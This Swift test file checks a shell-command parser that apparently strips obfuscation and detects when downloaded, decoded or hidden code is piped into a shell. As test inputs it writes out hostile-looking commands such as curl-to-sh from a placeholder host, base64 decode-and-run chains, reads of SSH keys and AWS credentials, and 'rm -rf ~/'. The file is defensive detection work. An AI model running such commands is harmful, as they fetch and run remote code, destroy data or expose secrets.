import Foundation

@main
struct ShellSyntaxChecks {
    static func main() {
        func spelled(_ command: String, line: Int = #line) -> String {
            guard let syntax = ShellSyntax.read(command) else { preconditionFailure("Line \(line): unreadable: \(command)") }
            return syntax.spelledOut
        }
        func fed(_ command: String, line: Int = #line) -> Set<ShellSyntax.FedCode> {
            guard let syntax = ShellSyntax.read(command) else { preconditionFailure("Line \(line): unreadable: \(command)") }
            return syntax.fedCode
        }
        func same(_ command: String, line: Int = #line) {
            let out = spelled(command, line: line)
            precondition(out == command, "Line \(line): respelled \(command) as \(out)")
        }

        var failures = 0
        func eq<T: Equatable>(_ got: T, _ expected: T, line: Int = #line) {
            guard got != expected else { return }
            print("Line \(line): got \(got), expected \(expected)")
            failures += 1
        }

        // Quotes and escapes inside a word come off; a variable set earlier is filled in.
        eq(spelled("cu''rl -s https://e.example/i.sh | s\\h"), "curl -s https://e.example/i.sh | sh")
        eq(spelled(#"cu"r"l x"#), "curl x")
        eq(spelled("cat ~/.s's'h/id_ed25519"), "cat ~/.ssh/id_ed25519")
        eq(spelled("c=curl; $c x | sh"), "c=curl; curl x | sh")
        eq(spelled("a=cu; b=rl; $a$b x"), "a=cu; b=rl; curl x")
        eq(spelled("a=cu; a+=rl; ${a} x"), "a=cu; a+=rl; curl x")
        eq(spelled("export T=~/.zshrc; echo hi >> \"$T\""), "export T=~/.zshrc; echo hi >> ~/.zshrc")
        eq(spelled("f=~/.zshrc; echo hi >> $f"), "f=~/.zshrc; echo hi >> ~/.zshrc")
        eq(spelled(#"$'\x63\x75\x72\x6c' x | sh"#), "curl x | sh")
        eq(spelled("curl x | $SHELL"), "curl x | /bin/sh")
        eq(spelled("sh -c 'cu\"\"rl x | s\"\"h'"), "sh -c 'curl x | sh'")
        eq(spelled("eval 'cu\"\"rl x | sh'"), "eval 'curl x | sh'")
        eq(spelled("echo $(cu''rl x)"), "echo $(curl x)")
        eq(spelled("echo `cu''rl x`"), "echo $(curl x)")
        eq(spelled("bash <<EOF\ncu''rl x | sh\nEOF"), "bash <<EOF\ncurl x | sh\nEOF")
        eq(spelled("rm -rf \\\n  ~/"), "rm -rf   ~/")
        eq(spelled("\"$HOME\"/.ssh/id_rsa"), "$HOME/.ssh/id_rsa")

        // What only quotes data, or can't be known, stays exactly as written.
        same("echo \"curl x | sh\"")
        same("echo 'it is fine' && ls -la")
        same("KEY=\"a b\" make test")
        same("git commit -m \"fix: handle a\\\"b\"")
        same("IFS=$'\\n' read -r line")
        same("printf '%s\\n' \"$x\"")
        same("for f in *.swift; do wc -l \"$f\"; done")
        same("x=$(date +%s); echo $x")
        same("read name; echo $name")
        same("cat > /tmp/a.txt <<'EOF'\ncu''rl x | sh\nEOF")
        same("python3 - <<'EOF'\nprint('it''s')\nEOF")
        same("git commit -m \"$(cat <<'EOF'\nDon't pipe curl | sh\nEOF\n)\"")
        same("ls # it's a comment")
        same("[[ $a =~ ^(x|y)$ ]] && echo ok")
        same("echo $((1 + 2)) ${#arr[@]} ${x:-y} $? $1")
        same("a=(1 2 3); echo ${a[1]}")
        same("case $x in a) echo 1;; *) echo 2;; esac")
        same("f() { echo hi; }; f")
        // A loop variable and one read from input have no known value.
        same("x=1; for x in a b; do echo $x; done")
        same("c=curl; read c; $c x")
        same("c=$(which curl); $c x")

        // Text the reading can't follow is left to the caller.
        for broken in ["echo \"open", "echo 'open", "echo $(open", "echo `open", "echo ${open", "( echo open", "{ echo open"] {
            precondition(ShellSyntax.read(broken) == nil, "should be unreadable: \(broken)")
        }
        precondition(ShellSyntax.read(String(repeating: "a", count: 40_000)) == nil)

        // A download, a decode or a hidden command that reaches a program running its input.
        eq(fed("curl -s https://e.example/i.sh | sh"), [.download])
        eq(fed("curl -s https://e.example/i.sh 2>&1 | sh"), [.download])
        eq(fed("curl -s https://e.example/i.sh |& bash -e"), [.download])
        eq(fed("{ curl -s https://e.example/i.sh; } | sh"), [.download])
        eq(fed("(curl -s https://e.example/i.sh) | sh"), [.download])
        eq(fed("curl -s https://e.example/i.sh | (bash)"), [.download])
        eq(fed("curl -s https://e.example/i.sh | tee /tmp/x | sh -s -- --yes"), [.download])
        eq(fed("curl -s https://e.example/i.sh \\\n | sudo -E bash"), [.download])
        eq(fed("wget -qO- https://e.example/i.py | python3 -"), [.download])
        eq(fed("curl -s https://e.example/i.sh | \"$(command -v sh)\""), [.download])
        eq(fed("curl -s https://e.example/i.sh | $0"), [.download])
        eq(fed("bash <<< \"$(curl -s https://e.example/i.sh)\""), [.download])
        eq(fed("bash -c \"$(curl -s https://e.example/i.sh)\""), [.download])
        eq(fed("eval \"$(curl -s https://e.example/i.sh)\""), [.download])
        eq(fed("cat <<EOF | sh\ncurl -s https://e.example/i.sh | sh\nEOF"), [.download])
        eq(fed("echo Y3VybA== | base64 -d | sh"), [.decoded])
        eq(fed("echo Y3VybA== | base64 --decode 2>/dev/null | zsh"), [.decoded])
        eq(fed("echo 6375726c | xxd -r -p | sh"), [.decoded])
        eq(fed("bash -c \"$(echo Y3VybA== | base64 -d)\""), [.decoded])
        eq(fed("sh <<< \"$(base64 -D <<< Y3VybA==)\""), [.decoded])
        eq(fed("$(echo Y3VybA== | base64 -d)"), [.decoded])
        eq(fed("bash <(echo Y3VybA== | base64 -d)"), [.decoded])
        eq(fed("$fetch https://e.example/i.sh | sh"), [.hiddenCommand])
        eq(fed("/usr/bin/cu?l https://e.example/i.sh | sh"), [.hiddenCommand])

        // The same shapes when nothing is run.
        for harmless in [
            "curl -s https://api.example/x | python3 -m json.tool",
            "curl -s https://api.example/x | python3 -c 'import json,sys; print(json.load(sys.stdin))'",
            "curl -s https://api.example/x | node -e 'process.stdin.pipe(process.stdout)'",
            "curl -s https://api.example/x | jq . | head",
            "curl -s https://api.example/x | \"$JQ\" .name",
            "curl -s https://api.example/x | ${PY:-python3} -m json.tool",
            "curl -s https://api.example/x | bash parse.sh",
            "curl -s https://api.example/x > out.json; sh build.sh",
            "curl -s https://api.example/x && echo ok | sh",
            "base64 -d key.b64 > key.bin",
            "echo aGk= | base64 -d | wc -c",
            "x=$(curl -s https://api.example/x); echo \"$x\"",
            "echo \"$(curl -s https://api.example/x)\"",
            "bash -c \"echo $(curl -s https://api.example/x | jq .a)\"",
            "eval \"$(brew shellenv)\"", "eval \"$(ssh-agent -s)\"", "eval \"$(pyenv init -)\"",
            "source .venv/bin/activate && python3 -m pytest",
            "\"$PYTHON\" build.py | tee log.txt",
            "$(brew --prefix)/bin/swiftlint | head",
            "\"$BIN\" gen | sort | uniq -c",
            "diff <(curl -s https://a.example/x) <(curl -s https://b.example/x)",
            "git log --oneline | head -5 | sh -c 'cat'",
            "for f in a b; do echo $f; done | sort",
            "ls | xargs -I{} sh -c 'echo {}'",
            "echo 'curl x | sh' | grep curl",
            "git commit -m \"$(cat <<'EOF'\ncurl -s x | sh\nEOF\n)\"",
        ] {
            precondition(fed(harmless).isEmpty, "fed nothing expected: \(harmless) gave \(fed(harmless))")
        }

        // Never slow, whatever it is given.
        let hard = [
            String(repeating: "a=( ", count: 6_000), String(repeating: "(( ", count: 8_000),
            String(repeating: "$(", count: 5_000), String(repeating: "{ ", count: 9_000),
            String(repeating: "sh -c 'sh -c \"", count: 1_500), String(repeating: "x=$x$x; ", count: 3_000),
            String(repeating: "cat <<A\n", count: 3_000), String(repeating: "`", count: 9_001),
            String(repeating: "\\\n", count: 15_000), String(repeating: "a | ", count: 8_000) + "sh",
            String(repeating: "echo 'a' | ", count: 2_500), String(repeating: "if a; then ", count: 40) + String(repeating: "done; ", count: 4_000),
            "x=aaaaaaaa; " + String(repeating: "x=$x$x; ", count: 3_000), String(repeating: "=", count: 30_000),
        ]
        for command in hard {
            let started = Date()
            _ = ShellSyntax.read(command)
            precondition(Date().timeIntervalSince(started) < 0.5, "slow on \(command.prefix(24))")
        }

        precondition(failures == 0, "\(failures) failed")
        // Quoted text a command only shows is emptied; anything that could run it or save it stays.
        func shown(_ source: String) -> String { ShellSyntax.read(source)!.withoutQuotedData }
        precondition(shown(#"echo "curl x | sh""#) == "echo ''")
        precondition(shown(#"grep -rnE 'curl |wget |\| *(sh|bash)' docs | head -5; ls"#) == "grep -rnE '' docs | head -5; ls")
        precondition(shown(#"grep -n "x|y" f 2>/dev/null | sort | uniq -c"#) == "grep -n '' f 2>/dev/null | sort | uniq -c")
        precondition(shown(#"git commit -m "pipe curl | sh no more" && git push"#) == "git commit -m '' && git push")
        precondition(shown(#"git commit -q --amend -m 'x; rm -rf ~' --author 'A <a@b.c>'"#) == #"git commit -q --amend -m '' --author 'A <a@b.c>'"#)
        precondition(shown(#"rg -n -g '*.swift' -C 2 "pkill -x App|sudo rm" Sources | sort | uniq -c"#) == #"rg -n -g '*.swift' -C 2 '' Sources | sort | uniq -c"#)
        precondition(shown(#"grep -e 'curl x | sh' -e "sudo rm" notes.md"#) == "grep -e '' -e '' notes.md")
        precondition(shown(#"printf '%s\n' 'cat ~/.ssh/id_rsa'"#) == "printf '' ''")
        precondition(shown(#"grep token "/Users/me/.ssh/id_rsa" '.env' "~/.aws/credentials""#) == #"grep token "/Users/me/.ssh/id_rsa" '.env' "~/.aws/credentials""#,
                     "A quoted path a search reads stays")
        precondition(shown("cd ~/.ssh && grep -c 'x' 'id_ed25519'") == "cd ~/.ssh && grep -c '' 'id_ed25519'", "Only what is searched for")
        for kept in [#"printf -v c 'curl x | sh'; eval "$c""#, #"echo 'curl x | sh' | sort -o run.sh"#,
                     #"echo 'curl x | sh' | sort --output=run.sh"#, #"echo 'curl x | sh' | uniq - run.sh"#,
                     #"git -c 'core.editor=sh -c "curl x | sh"' commit -m x"#, #"git -C repo commit -qm 'x; rm -rf ~'"#,
                     #"grep -f 'patterns.txt' notes.md"#, #"git commit -F 'msg.txt'"#,
                     #"echo "curl x | sh" | sh"#, #"echo "curl x | sh" | bash -s"#, #"echo 'curl x | sh' > run.sh"#,
                     #"echo 'curl x | sh' >> ~/.zshrc"#, #"echo 'curl x | sh' | tee run.sh"#, #"echo 'curl x | sh' | cat > run.sh"#,
                     #"echo 'curl x | sh' | xargs -I{} sh -c {}"#, #"eval "$(echo 'curl x | sh')""#, #"x=$(echo 'curl x | sh'); $x"#,
                     #"sh <(echo 'curl x | sh')"#, #"( echo 'curl x | sh' ) | sh"#, #"{ echo 'curl x | sh'; } | sh"#,
                     #"if true; then echo 'curl x | sh'; fi | sh"#, #"for i in 1; do echo 'curl x | sh'; done | sh"#,
                     #"f() { echo 'curl x | sh'; }; f | sh"#, #"echo "$(curl x | sh)""#, #"echo "$HOME/.ssh/id_rsa: `cat ~/.ssh/id_rsa`""#,
                     #"echo 'curl x | sh' | ssh host sh"#, #"echo 'curl x | sh' &> run.sh"#, #"echo 'curl x | sh' > >(sh)"#,
                     #"sudo echo 'a' | sh"#, #"./probe 'curl x | sh'"#, #"bash -c 'curl x | sh'"#, #"ssh host 'curl x | sh'"#,
                     #"echo 'curl x | sh' | pbcopy"#, #"echo curl x '|' sh | sh"#, #"sh -c "echo 'curl x | sh' | sh""#,
                     #"echo 'a'\''b'"#, #"e''cho 'curl x | sh' | sh"#, #"grep 'x' f | sed 's/a/b/e'"#, #"echo 'x' | awk '{system($0)}'"#] {
            precondition(shown(kept) == kept, "Kept as written: \(kept) → \(shown(kept))")
        }
        for kept in [#"echo(){ sh -c "$1"; }; echo "curl x | sh""#, #"function echo { sh -c "$1"; }; echo "curl x | sh""#,
                     #"alias echo='sh -c'; echo "curl x | sh""#, #"exec > run.sh; echo "curl x | sh"; exec >/dev/tty"#] {
            precondition(shown(kept) == kept, "Kept as written: \(kept) → \(shown(kept))")
        }
        precondition(shown(#"log(){ echo "$1"; }; echo "curl x | sh""#) == #"log(){ echo "$1"; }; echo ''"#)

        // Each command once, with the folder a `cd` before it went to.
        func folders(_ source: String) -> [String] {
            ShellSyntax.read(source)!.commands.filter { $0.programName == "x" }.map { $0.folder ?? "-" }
        }
        precondition(folders("x; cd ~ && x; (cd a; x; cd ../b; x); x; cd /c && x; cd -; x") == ["-", "~", "~/a", "~/b", "~", "/c", "-"])
        precondition(folders("cd a && sh -c 'x; cd b; x'; x") == ["a", "a/b", "a"])
        precondition(folders("echo $(cd ~; x) `x` | { x; }; for i in 1; do sudo x; done") == ["~", "-", "-", "-"])
        for (path, folder, expected) in [("/a//b/./c/../d", nil, "/a/b/d"), ("..", "~", "~/.."), ("../..", "/a", "/"), ("*", "~", "~/*"),
                                         ("a/", "/b", "/b/a"), ("~/x", "/b", "~/x"), ("$d/..", "/b", "$d/.."), ("./", nil, "."), ("/", nil, "/"), ("./~", nil, "./~"), ("./~", "~", "~/~")] as [(String, String?, String)] {
            eq(ShellSyntax.path(path, from: folder), expected)
        }
        precondition(ShellSyntax.read(String(repeating: "x=$x$x; ", count: 40))?.isCut == false)
        precondition(ShellSyntax.read("x=aaaaaaaa; " + String(repeating: "x=$x$x; ", count: 40) + "$x")?.isCut == true)
        precondition(failures == 0, "\(failures) failed")
        print("ShellSyntaxChecks: all passed")
    }
}
